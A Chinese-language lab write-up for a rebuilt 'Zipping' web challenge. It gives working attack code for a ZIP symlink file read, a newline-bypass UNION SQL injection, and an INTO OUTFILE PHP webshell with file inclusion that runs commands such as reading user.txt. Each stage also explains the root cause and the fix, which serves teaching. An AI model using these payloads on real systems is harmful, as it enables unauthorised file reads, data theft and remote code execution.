# Zipping — 完整题解

<!-- TTP-WRITEUP:COMMON:BEGIN -->
## 环境与复现范围

Zipping Watches 是一个提供商品目录、商品详情、购物车、订单申请和 Careers 简历提交的 Web 应用。靶机通过 TCP 8080 提供 HTTP 服务；三个 Challenge 共用同一台靶机与同一个镜像。

本 Lab 交付三个独立的 Web 学习目标：ZIP 简历处理、商品详情查询、数据库文件写入与页面加载。三个 Challenge 分别提交不同位置的 Flag。当前 TryToPwn 版本是 Web-only 重建，不包含 SSH 或 Linux Root 阶段。

访问地址为 `http://TARGET_IP:8080/`。将 `TARGET_IP` 替换为平台分配的靶机地址，不需要额外配置 hosts。

原始 PHP 应用源码未公开。页面和正常商城流程依据公开资料重建；上传、ZIP 解压、MariaDB 查询和 PHP 页面加载均由真实组件处理，不使用模拟解析器或伪造文件读取接口。

## 资料来源

- [Hack The Box — Zipping](https://www.hackthebox.com/machines/zipping)
- [0xdf — HTB Zipping](https://0xdf.gitlab.io/2024/01/13/htb-zipping.html)
- [Jacob Krell — Zipping](https://jacobkrell.com/writeups/ctf-writeups/htb-machines/zipping)
- [PHP ZipArchive documentation](https://www.php.net/manual/en/class.ziparchive.php)
<!-- TTP-WRITEUP:COMMON:END -->

<!-- TTP-WRITEUP:STAGE:BEGIN archive-flag -->
## 第一阶段：检查简历档案的服务器端处理

### 目标与前置条件

从 Careers 页面开始。正常流程要求应聘者提交一个 ZIP 档案，档案中只能包含一份 PDF 简历。本阶段的目标是确认服务器解压并发布简历后，是否仍能保证文件内容处于上传目录的预期边界内。

### 侦察与判断

先提交一个普通 ZIP/PDF，观察页面返回的上传状态和文件链接。再检查 ZIP 中的文件条目类型。ZIP 不仅可以保存普通文件，也能通过 Unix 外部属性记录符号链接（symlink）。

服务器先使用 PHP ZipArchive 检查条目数量和扩展名，之后交给系统 unzip 解压，再把解压结果移动到 Web 可访问的 uploads 目录。应同时关注校验阶段和真正执行解压的组件是否对文件类型采取相同的限制。

### 利用过程与 Flag 验证

构造一个只有一个条目的 ZIP。条目名称仍为 portfolio.pdf，但 Unix 文件类型设置为符号链接，链接目标指向服务器上的 PHP 配置文件：

~~~python
import stat
import zipfile

with zipfile.ZipFile("resume.zip", "w", compression=zipfile.ZIP_STORED) as archive:
    info = zipfile.ZipInfo("portfolio.pdf")
    info.create_system = 3
    info.external_attr = (stat.S_IFLNK | 0o777) << 16
    archive.writestr(info, "/var/www/html/shop/config.php")
~~~

将 ZIP 上传到 Careers 页面：

~~~
curl -i -F 'zip_file=@resume.zip' http://TARGET_IP:8080/upload.php
~~~

上传成功后，页面会返回一个位于 /uploads/ 下的文件链接。访问该链接，检查返回内容中的应用配置标记，读取第一枚 Flag。

### 原理与漏洞根因

PHP ZipArchive 的条目数量和文件扩展名检查并不等于对解压后文件类型的验证。归档条目可以携带 Unix symlink 元数据；当前提取器会保留该链接，并将其放入 Web 可访问目录。浏览器访问链接时，Web 服务跟随符号链接读取了链接目标。

这属于归档解压过程中的路径/文件类型信任问题。应用只验证了条目名称和扩展名，却没有保证最终落盘对象是普通文件，也没有验证解压后的真实路径仍位于目标目录内。

### 防护与修复

拒绝归档中的符号链接、硬链接、设备文件和路径穿越条目；解压前检查每个条目的 Unix 文件类型，解压后再次使用真实路径校验目标目录边界。更安全的做法是自行逐条提取普通文件，并将文件写入不可执行、不可跟随链接的隔离目录。
<!-- TTP-WRITEUP:STAGE:END archive-flag -->

<!-- TTP-WRITEUP:STAGE:BEGIN query-flag -->
## 第二阶段：检查商品详情查询

### 目标与前置条件

从公开商品目录进入任意商品详情页。本阶段不依赖 Careers 上传阶段的 Flag；目标是确认商品编号如何进入数据库查询，并读取商城中未显示在公开目录的业务记录。

### 侦察与判断

商品详情页使用 page 参数选择页面，再使用 id 参数选择商品。输入过滤器试图拒绝字母和 SQL 特殊字符，但过滤逻辑使用了正则表达式锚点与换行敏感的点号行为。

先确认普通商品编号可以正常显示，再观察带有明显 SQL 语法的输入会被重定向。接下来需要判断过滤器是否把换行后的内容纳入同一次匹配。

### 利用过程与 Flag 验证

将换行符放在商品编号参数开头，使正则表达式开头的点号无法跨越换行。第二行再提供 UNION 查询，并让第二列返回 internal_notes 表中的 note 字段：

~~~text
100' UNION SELECT 1,(SELECT note FROM internal_notes WHERE id=1),3,4,5,6,7,8-- -1
~~~

使用 Python 生成包含真实换行的查询 URL，再访问输出的地址：

~~~python
from urllib.parse import urlencode

value = chr(10) + "100' UNION SELECT 1,(SELECT note FROM internal_notes WHERE id=1),3,4,5,6,7,8-- -1"
print("http://TARGET_IP:8080/shop/index.php?" + urlencode({"page": "product", "id": value}))
~~~

查询结果会进入商品详情模板的描述字段。检查响应内容，读取第二枚 Flag。

### 原理与漏洞根因

过滤器并没有真正验证完整的商品编号。正则表达式中的点号默认不匹配换行，且多行输入可以让开头部分与后续内容分开匹配。输入因此绕过了表面过滤，进入字符串拼接的 SQL 查询。

查询使用 PDO prepare() 并不代表它自动安全：如果 SQL 字符串已经包含用户输入，prepare 只会准备这条已经拼接完成的语句，并不会把其中的输入重新变成参数。

### 防护与修复

将商品编号严格解析为正整数，再使用占位符绑定参数，例如 `SELECT ... WHERE id = ?`。不要使用正则表达式过滤 SQL 语法，也不要把用户输入拼接进 SQL 字符串。数据库账户只应拥有商城运行所需的最小权限。
<!-- TTP-WRITEUP:STAGE:END query-flag -->

<!-- TTP-WRITEUP:STAGE:BEGIN execution-flag -->
## 第三阶段：从数据库写入到 Web 执行

### 目标与前置条件

从公开商城的商品详情页开始。本阶段独立于前两个 Flag 的提交结果，但需要理解商品查询如何进入 MariaDB，以及商城如何加载页面文件。目标是取得 Web 服务运行账户持有的第三枚 Flag。

### 侦察与判断

商品详情查询存在与第二阶段相同的输入边界问题。继续检查数据库账户权限与页面加载逻辑：数据库账户拥有 FILE 权限，而商城页面会根据 page 参数检查并包含对应的 PHP 文件。

需要确认数据库能否将查询结果写入 Web 进程可访问的临时目录，以及页面加载逻辑是否会把用户控制的路径直接作为 PHP 文件包含目标。

### 利用过程与 Flag 验证

先构造一段最小 PHP 内容，并将其转换为十六进制，避免 SQL 字符串中的引号影响语句结构：

~~~python
php = '<?php if(isset($_GET["cmd"])) system($_GET["cmd"]); ?>'
payload_hex = php.encode().hex()
import secrets
from urllib.parse import urlencode

path = "/dev/shm/zipping-" + secrets.token_hex(5) + ".php"
sql = chr(10) + "100' UNION SELECT 0x" + payload_hex + ",2,3,4,5,6,7,8 INTO OUTFILE '" + path + "'-- -1"
print("SQL URL: http://TARGET_IP:8080/shop/index.php?" + urlencode({"page": "product", "id": sql}))
print("Execution URL: http://TARGET_IP:8080/shop/index.php?" + urlencode({"page": path[:-4], "cmd": "id"}))
print("Flag URL: http://TARGET_IP:8080/shop/index.php?" + urlencode({"page": path[:-4], "cmd": "cat /home/rektsu/user.txt"}))
~~~

将 sql 放入 id 参数，并保留开头的换行。该查询会通过 MariaDB SELECT ... INTO OUTFILE 写入一个新的 PHP 文件。文件必须使用一个尚不存在的随机名称，避免 OUTFILE 因目标文件已存在而失败。

接着调用商城的页面加载入口。page 参数使用不带 `.php` 后缀的文件路径，cmd 参数先设置为 id：

~~~text
http://TARGET_IP:8080/shop/index.php?page=/dev/shm/zipping-<random>&cmd=id
~~~

页面加载逻辑会补上 `.php` 后缀并包含该文件。确认响应中的执行身份为 www-data。最后将 cmd 设置为 cat /home/rektsu/user.txt，从响应中读取第三枚 Flag。执行权限止于普通 Web 服务账户，不需要 SSH 或 Linux Root。

### 原理与漏洞根因

这里由两个独立的信任边界问题组成：MariaDB 账户拥有过宽的 FILE 权限，允许查询结果写入服务器文件系统；PHP 页面加载逻辑又允许用户控制被包含的文件路径。前者负责写入 PHP 文件，后者负责让 Web 进程执行该文件。

单独的 SQL 注入并不必然等于代码执行。只有当数据库账户权限、文件写入位置、Web 进程可访问性和 PHP include 行为同时满足条件时，才能形成从数据库到 Web 执行的完整链条。

### 防护与修复

移除商城数据库账户不必要的全局 FILE 权限，并通过 secure_file_priv 限制数据库文件操作范围。页面加载逻辑应使用服务端固定映射或白名单，不应把用户输入拼接成 include 路径。数据库查询必须使用真正的参数绑定，并对商品编号执行严格类型校验。
<!-- TTP-WRITEUP:STAGE:END execution-flag -->
